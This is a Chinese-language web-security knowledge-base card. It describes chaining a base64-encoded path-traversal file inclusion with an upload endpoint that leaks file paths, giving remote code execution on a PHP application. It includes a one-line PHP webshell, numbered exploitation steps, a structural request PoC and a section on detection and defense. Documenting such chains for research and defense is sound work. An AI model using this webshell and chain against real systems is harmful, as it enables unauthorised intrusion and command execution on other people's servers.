---
id: web-php-file-inclusion-base64-path-param-traversal-upload-temp-include-rce
title: LFI 包含上传到非 Web 目录的临时文件拿 RCE：base64 路径参数路径遍历 + 任意文件上传组合拳
type: scenario
domain: web
path: web/php/file-inclusion
technique: lfi-include-uploaded-temp-file-outside-webroot
tags:
- lfi
- path-traversal
- file-upload
- file-inclusion
- base64
- webshell
- rce
- php
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1274
  verified_at: '2026-12-14T21:09:33+08:00'
  notes: 已对照原文核对：frameManagerPath 为 base64 路径、/etc/passwd（L2V0Yy9wYXNzd2Q=）读取、上传响应 temp_name 泄露非 Web 目录路径、相对路径 base64 包含执行、uname -a 回显 RCE 均与原文及 8 张截图一致；原文 base64 串与截图文件名出入已在卡内注明，PoC 为结构示意。无比赛名、无 sources 字段，路径合法。
url: /docs/web/php/file-inclusion/web-php-file-inclusion-base64-path-param-traversal-upload-temp-include-rce/
draft: false
kb_aliases:
- LFI+文件上传组合拳
- 上传临时路径包含
- frameManagerPath 路径遍历
- 上传与包含组合 getshell
---

## 一句话结论

当目标同时存在"参数可控的服务端文件包含/加载"和"可上传任意文件但存储目录不可从 Web 直接访问"时，先把 PHP webshell 上传并利用响应回显的存储路径，换算成相对路径、base64 编码后送入包含参数，服务端 include 时即执行上传文件里的 PHP 代码拿到 RCE——上传漏洞单用鸡肋，两者组合成完整利用链。

## 原理

- **包含点**：`defaultframe_toolbar_load.php` 的 POST 参数 `frameManagerPath` 接收 base64 编码的相对路径，服务端解码后用于加载/包含 JS 类文件（如 `document/generic/gn_defaultframe/class.doc_document_view_frame.inc`）。参数未过滤路径穿越，把 base64 换成 `/etc/passwd` 的 `L2V0Yy9wYXNzd2Q=` 即可读取任意文件（响应 500 但内容回显在响应里）。
- **上传点**：`document_import_file_action.php?dragndrop=1` 接受任意扩展名，响应 JSON 的 `temp_name` 直接回显服务器存储路径（如 `/wwwroot/temp/265c05eb.php`）；但该目录不在 Web 可访问路径下（外部直接访问 `/wwwroot/...` 失败），单用上传无法执行。
- **组合**：上传 PHP webshell（`shell_exec($_POST['cmd'])` 一类），从响应取存储路径；按包含点所在目录换算相对路径，base64 编码后作为 `frameManagerPath` 传入，服务端 include 执行 PHP 代码，`cmd=uname -a` 回显主机信息即 RCE。
- **为什么成立**：PHP `include/require` 不关心被包含文件的扩展名和存放目录是否在 webroot 内，只要进程可读、内容含 PHP 代码就会执行。上传点负责"写入文件内容"，包含点负责"给文件一个执行入口"，两者单独都不完整。

## 触发条件

- 存在接受用户路径并进入 include/require/文件加载的参数（本例为 base64 编码的相对路径），且未拦截 `../` 穿越；
- 存在任意文件上传，响应泄露存储路径（或路径可预测、可爆破）；
- 上传目录与包含执行点在同一服务器文件系统、PHP 进程可读；
- 后端为 PHP 等"包含即执行"的语言环境。

## 利用步骤

1. 抓包观察包含参数为 base64；解码得到正常相对路径，确认服务端会加载该路径文件。
2. 用 `../../../../etc/passwd` 的 base64（`L2V0Yy9wYXNzd2Q=`）替换，验证任意文件读取（响应报错但回显文件内容）。
3. 找到任意上传点，上传 `shell.php`（`<?php if(!empty($_POST['cmd'])){ echo shell_exec($_POST['cmd']); } ?>`），从响应 JSON 的 `temp_name` 字段取存储路径。
4. 以包含点所在目录为基准，把上传文件路径换算成相对路径，base64 编码后 POST 到包含参数。
5. 请求包含点并附带 `cmd=uname -a`，响应中出现命令输出即 getshell。

## PoC

请求结构示意（占位域名，按原文截图重写，未复测）：

```text
# 1) 任意文件读取验证
POST /generic/.../defaultframe_toolbar_load.php
frameManagerPath=L2V0Yy9wYXNzd2Q=          # base64("/etc/passwd")

# 2) 任意文件上传，响应泄露存储路径
POST /document/.../document_import_file_action.php?dragndrop=1
multipart: Filename=shell.php, Filedata=<?php system($_POST['cmd']);?>
-> {"temp_name":".../wwwroot/temp/12efe96e.php","success":"true"}

# 3) 换算相对路径后 base64 编码，包含执行
POST /generic/.../defaultframe_toolbar_load.php
frameManagerPath=<base64(相对路径到 temp/12efe96e.php)>

# 4) 执行命令
POST /generic/.../defaultframe_toolbar_load.php?cmd=uname -a
```

说明：原文为目标打码的赏金项目实战，截图确认最终 `uname -a` 回显 Linux 主机信息；文中给出的 base64 路径串与截图中的上传文件名存在出入，PoC 按截图请求结构重写为结构示意。

## 变体与关联

- 变体：上传路径不回显时可预测临时文件名或爆破；包含点支持 `php://filter` 时可先 base64 读取源码再找其他入口；无上传点时可改为包含日志、会话文件等可控内容载体。
- 关联：[[web-php-file-inclusion-session-upload-progress-lfi-shell]]（session 文件包含）、[[web-php-file-inclusion-quoted-printable-crash-tmp-upload-persist-lfi]]（上传临时文件驻留后包含）、[[web-php-file-inclusion-input-wrapper-post-code-webshell]]（php://input 直接执行 POST 代码）、[[web-php-file-inclusion-cmseasy-language-edit-lang-choice-upload-image-rce]]（CMS 场景下的上传图片马 + include 组合）。
- 边界：包含参数若限制后缀或禁止 `../`，需配合截断/伪协议等技巧；上传目录与包含执行点不在同一主机时 LFI 不可达；上传内容需符合目标语言语法才会执行。

## 检测与防御

- 检测：审计所有接收路径的参数（尤其 base64 编码的），确认是否流入 include/require/文件加载；检查上传接口是否回显服务器存储路径；监控 base64 解码后含 `../` 的请求。
- 防御：包含路径使用白名单映射（枚举 key → 固定文件），不接受用户路径；上传目录移出 Web 与包含可及范围并禁止脚本执行；上传响应不回显服务器路径；base64 只是编码不是安全校验。
